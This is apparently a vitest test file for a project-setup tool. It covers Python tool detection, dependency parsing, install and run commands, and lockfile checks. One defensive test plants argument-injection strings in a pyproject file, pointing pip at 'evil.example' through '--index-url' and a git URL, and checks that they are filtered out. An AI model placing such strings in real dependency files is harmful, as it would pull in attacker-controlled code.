import { describe, it, expect } from "vitest";
import * as fs from "node:fs";
import * as path from "node:path";
import { detectPythonTool, parsePipfileDeps, parsePyprojectDeps, pyDeclares, pyExec, pyInstallSteps, pyModule } from "../pythonTooling";
import { buildProjectContext } from "../contextBuilder";
import { checkLockedDeps, parseLockedPackages } from "../../setup/pythonDeps";
import { getPendingInstallSteps } from "../../setup/installer";
import { venvPython } from "../../setup/pythonDeps";
import { commandsOf, ctxOf, mkProject } from "./helpers";

const WIN = process.platform === "win32";
const tool = (files: Record<string, string>) => detectPythonTool(ctxOf(files));
const PYPROJECT = '[project]\nname = "x"\ndependencies = [\n  "fastapi>=0.100",\n  "uvicorn[standard]>=0.20",\n]\n';

describe("Python tool selection", () => {
  it("pip for requirements.txt, and for a bare pyproject (installed with -e . )", () => {
    expect(tool({ "requirements.txt": "flask\n" })).toMatchObject({ tool: "pip", source: "requirements" });
    expect(tool({ "pyproject.toml": PYPROJECT })).toMatchObject({ tool: "pip", source: "pyproject" });
  });
  it("uv by uv.lock or [tool.uv]; Poetry by poetry.lock or [tool.poetry]; Pipenv by Pipfile(.lock)", () => {
    expect(tool({ "uv.lock": "", "pyproject.toml": PYPROJECT })).toMatchObject({ tool: "uv", source: "lock" });
    expect(tool({ "pyproject.toml": PYPROJECT + "[tool.uv]\ndev-dependencies = []\n" })).toMatchObject({ tool: "uv", source: "pyproject" });
    expect(tool({ "poetry.lock": "", "pyproject.toml": "[tool.poetry]\nname='x'" })).toMatchObject({ tool: "poetry", source: "lock" });
    expect(tool({ "pyproject.toml": "[tool.poetry]\nname='x'\n[tool.poetry.dependencies]\npython='^3.11'" }).tool).toBe("poetry");
    expect(tool({ Pipfile: "[packages]\nflask='*'" })).toMatchObject({ tool: "pipenv", source: "pipfile" });
    expect(tool({ "Pipfile.lock": "{}", Pipfile: "" })).toMatchObject({ tool: "pipenv", source: "lock" });
  });
  it("conflicting tools: a lockfile beats a tool table, and the choice is explained", () => {
    const d = tool({ "uv.lock": "", "pyproject.toml": "[tool.poetry]\nname='x'", "requirements.txt": "flask" });
    expect(d.tool).toBe("uv");
    expect(d.warnings.join(" ")).toMatch(/Several Python tools/);
    expect(d.warnings.join(" ")).toMatch(/requirements\.txt is also present/);
    expect(tool({ "poetry.lock": "", "pyproject.toml": "[tool.uv]\n" }).tool).toBe("poetry"); // lock (rank 0) beats table (rank 1)
  });
  it("PDM is reported as unsupported instead of being mistaken for pip", () => {
    expect(tool({ "pdm.lock": "", "requirements.txt": "flask" }).warnings.join(" ")).toMatch(/PDM is not supported/);
  });
});

describe("declared dependencies are parsed, not substring-matched", () => {
  it("pyproject: PEP 621 arrays (multi-line, single-line, extras), optional deps, dependency groups, Poetry tables", () => {
    const text = [
      '[project]\nname = "fastapi-demo"\ndescription = "uses django somewhere"',
      'dependencies = ["requests>=2", "uvicorn[standard]>=0.2"]',
      '[project.optional-dependencies]\ndev = ["pytest", "black"]',
      '[dependency-groups]\ntest = ["coverage"]',
      '[tool.poetry.dependencies]\npython = "^3.11"\nflask = "^3"\n"my-pkg" = { version = "1" }',
      '[tool.poetry.group.dev.dependencies]\nruff = "*"',
    ].join("\n");
    // Quoted Poetry keys (`"my-pkg" = ...`) are a known gap: they are not parsed.
    expect(parsePyprojectDeps(text).sort()).toEqual(["black", "coverage", "flask", "pytest", "requests", "ruff", "uvicorn"]);
  });
  it("Pipfile packages and dev-packages", () => {
    expect(parsePipfileDeps('[source]\nname="pypi"\n[packages]\nflask = "*"\n"django-cors-headers" = "*"\n[dev-packages]\npytest = "*"').sort()).toEqual(["django-cors-headers", "flask", "pytest"]);
  });
  it("names are matched exactly: flask-cors is not flask; names are normalised", () => {
    const ctx = ctxOf({ "requirements.txt": "Flask_Cors==4.0\nPyYAML\n" });
    expect(pyDeclares(ctx, "flask")).toBe(false);
    expect(pyDeclares(ctx, "flask-cors")).toBe(true);
    expect(pyDeclares(ctx, "pyyaml")).toBe(true);
  });
  it("malicious dependency strings in pyproject can never become pip arguments", () => {
    const evil = '[project]\nname="x"\ndependencies = ["--index-url=http://evil.example", "-e git+https://evil.example/x.git", "fastapi"]\n';
    const dir = mkProject({ "pyproject.toml": evil, "main.py": "app = FastAPI()" });
    const { install } = commandsOf(dir);
    const steps = install.flatMap((s) => s.args).join(" ");
    expect(steps).not.toMatch(/evil/);
    expect(install.find((s) => s.id === "pip-install")?.args).toEqual(["install", "-e", "."]);
  });
});

describe("install and run commands per tool", () => {
  const dec = (t: "pip" | "uv" | "poetry" | "pipenv", source = "requirements" as const) => ({ tool: t, reasons: [], warnings: [], source });
  it("install steps", () => {
    expect(pyInstallSteps(dec("pip")).map((s) => [s.id, s.args])).toEqual([["create-venv", ["-m", "venv", ".venv"]], ["pip-install", ["install", "-r", "requirements.txt"]]]);
    expect(pyInstallSteps(dec("pip", "pyproject" as never)).find((s) => s.id === "pip-install")?.args).toEqual(["install", "-e", "."]);
    expect(pyInstallSteps(dec("uv"))[0]).toMatchObject({ id: "uv-sync", command: "uv", args: ["sync", "--no-install-project"] });
    expect(pyInstallSteps(dec("poetry"))[0]).toMatchObject({ id: "poetry-install", command: "poetry", args: ["install", "--no-root"] });
    expect(pyInstallSteps(dec("pipenv"))[0]).toMatchObject({ id: "pipenv-install", command: "pipenv", args: ["install"] });
  });
  it("run commands never install implicitly (uv run --no-sync)", () => {
    expect(pyExec(dec("uv"), "uvicorn", ["app:app"])).toEqual({ command: "uv", args: ["run", "--no-sync", "uvicorn", "app:app"] });
    expect(pyExec(dec("poetry"), "uvicorn", ["app:app"])).toEqual({ command: "poetry", args: ["run", "uvicorn", "app:app"] });
    expect(pyExec(dec("pipenv"), "uvicorn", ["app:app"])).toEqual({ command: "pipenv", args: ["run", "uvicorn", "app:app"] });
    expect(pyExec(dec("pip"), "uvicorn", ["app:app"]).command).toBe(WIN ? ".venv\\Scripts\\uvicorn" : ".venv/bin/uvicorn");
    expect(pyModule(dec("uv"), "flask", ["run"]).args).toEqual(["run", "--no-sync", "python", "-m", "flask", "run"]);
  });
  it("end to end: FastAPI + uv / Poetry / Pipenv projects", () => {
    const main = { "main.py": "from fastapi import FastAPI\napp = FastAPI()" };
    const uv = commandsOf(mkProject({ ...main, "uv.lock": "", "pyproject.toml": PYPROJECT }));
    expect(uv.out.result?.pythonTool).toBe("uv");
    expect(uv.start[0]).toMatchObject({ command: "uv", args: ["run", "--no-sync", "uvicorn", "main:app", "--reload"] });
    expect(uv.install).toHaveLength(1);
    const poetry = commandsOf(mkProject({ ...main, "poetry.lock": "", "pyproject.toml": '[tool.poetry]\nname="x"\n[tool.poetry.dependencies]\npython="^3.11"\nfastapi="^0.100"\nuvicorn="*"' }));
    expect(poetry.start[0]).toMatchObject({ command: "poetry", args: ["run", "uvicorn", "main:app", "--reload"] });
    const pipenv = commandsOf(mkProject({ ...main, Pipfile: '[packages]\nfastapi = "*"\nuvicorn = "*"' }));
    expect(pipenv.start[0]).toMatchObject({ command: "pipenv", args: ["run", "uvicorn", "main:app", "--reload"] });
    expect(pipenv.out.result?.reasons.some((r) => /python tool: pipenv/.test(r))).toBe(true);
  });
});

describe("lockfile-based dependency checks (uv / Poetry / Pipenv)", () => {
  const UV_LOCK = '[[package]]\nname = "myapp"\nversion = "0.1.0"\nsource = { editable = "." }\n\n[[package]]\nname = "fastapi"\nversion = "0.110.0"\n\n[[package]]\nname = "Uvicorn"\nversion = "0.29.0"\n';
  const POETRY_LOCK = '[[package]]\nname = "fastapi"\nversion = "0.1"\n\n[[package]]\nname = "starlette"\nversion = "0.2"\n';
  it("parses lockfiles and excludes the project's own package", () => {
    const d = mkProject({ "uv.lock": UV_LOCK, "poetry.lock": POETRY_LOCK, "Pipfile.lock": JSON.stringify({ default: { Flask: {} }, develop: { pytest: {} } }) });
    expect(parseLockedPackages(d, "uv")).toEqual(["fastapi", "uvicorn"]);
    expect(parseLockedPackages(d, "poetry")).toEqual(["fastapi", "starlette"]);
    expect(parseLockedPackages(d, "pipenv")).toEqual(["flask"]);
  });
  const withVenv = (files: Record<string, string>) => {
    const d = mkProject(files);
    const py = venvPython(path.join(d, ".venv"));
    fs.mkdirSync(path.dirname(py), { recursive: true });
    fs.writeFileSync(py, "");
    return d;
  };
  it("states: no venv, broken interpreter, missing, ok, unverifiable", () => {
    const none = mkProject({ "uv.lock": UV_LOCK });
    expect(checkLockedDeps(none, "uv", () => ({})).state).toBe("no-venv");
    const d = withVenv({ "uv.lock": UV_LOCK });
    expect(checkLockedDeps(d, "uv", () => null).state).toBe("no-venv");
    expect(checkLockedDeps(d, "uv", () => ({ pip: "1", fastapi: "1" }))).toMatchObject({ state: "missing", missing: ["uvicorn"] });
    expect(checkLockedDeps(d, "uv", () => ({ fastapi: "1", uvicorn: "1" })).state).toBe("ok");
    expect(checkLockedDeps(withVenv({}), "uv", () => ({ pip: "1" })).state).toBe("unverifiable");
  });
  it("install steps are pending until the venv really holds the locked packages", () => {
    const steps = [{ id: "uv-sync", label: "uv", command: "uv", args: ["sync", "--no-install-project"] }];
    const d = withVenv({ "uv.lock": UV_LOCK });
    expect(getPendingInstallSteps(d, steps, { listInstalled: () => ({ fastapi: "1" }) })).toHaveLength(1);
    expect(getPendingInstallSteps(d, steps, { listInstalled: () => ({ fastapi: "1", uvicorn: "1" }) })).toHaveLength(0);
    expect(getPendingInstallSteps(mkProject({ "uv.lock": UV_LOCK }), steps)).toHaveLength(1);
  });
});

describe("pending checks for every package manager", () => {
  const step = (command: string, args: string[], id = "x") => ({ id, label: id, command, args });
  it.each(["npm", "pnpm", "yarn", "bun"])("%s install: pending without node_modules, done with it (or Yarn PnP)", (pm) => {
    const d = mkProject({});
    expect(getPendingInstallSteps(d, [step(pm, ["install"])])).toHaveLength(1);
    fs.mkdirSync(path.join(d, "node_modules"));
    expect(getPendingInstallSteps(d, [step(pm, ["install"])])).toHaveLength(0);
    const pnp = mkProject({ ".pnp.cjs": "" });
    expect(getPendingInstallSteps(pnp, [step("yarn", ["install"])])).toHaveLength(0);
  });
  it("composer, dotnet, bundle and docker build", () => {
    const d = mkProject({});
    const steps = [step("composer", ["install"], "composer-install"), step("dotnet", ["restore"], "dotnet-restore"), step("bundle", ["install"], "bundle-install"), step("docker", ["build"], "docker-build")];
    expect(getPendingInstallSteps(d, steps)).toHaveLength(4);
    fs.mkdirSync(path.join(d, "vendor"), { recursive: true });
    fs.writeFileSync(path.join(d, "vendor", "autoload.php"), "");
    fs.mkdirSync(path.join(d, "obj"));
    fs.writeFileSync(path.join(d, "obj", "project.assets.json"), "{}");
    expect(getPendingInstallSteps(d, steps).map((s) => s.id)).toEqual(["bundle-install", "docker-build"]);
  });
});

void buildProjectContext;
